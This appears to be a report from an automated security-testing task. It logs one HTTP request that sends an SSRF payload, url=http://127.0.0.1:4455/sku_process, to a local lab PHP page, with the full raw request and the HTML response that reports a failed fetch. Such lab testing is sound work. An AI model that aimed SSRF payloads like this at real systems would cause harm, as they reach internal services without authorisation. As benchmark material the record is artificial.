# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-7
- **Identifier**: test_sku_url_ssrf_sku_process_
- **Call ID**: 3EyuhkxkvW3aU7JhzwvF3ZAB7YJ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
https: auto
method: POST
post-params: url=http://127.0.0.1:4455/sku_process
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (297 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 47

url=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process
[info] remote 127.0.0.1:8081 is open
[info] dns: 148ns, connect: 173.112µs, server: 35.82547ms, total: 36.542581ms
[info] response: HTTP/1.1 200 OK (body size: 617)
[info] request packet [size:297] saved to /home/djx/yakit-projects/temp/http-request-1111100501.txt
[info] response packet [size:815] saved to /home/djx/yakit-projects/temp/http-response-1112865321.txt
[info] response packet (815 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 07:34:12 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 617

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_process" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"failure","message":"No data received."}
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
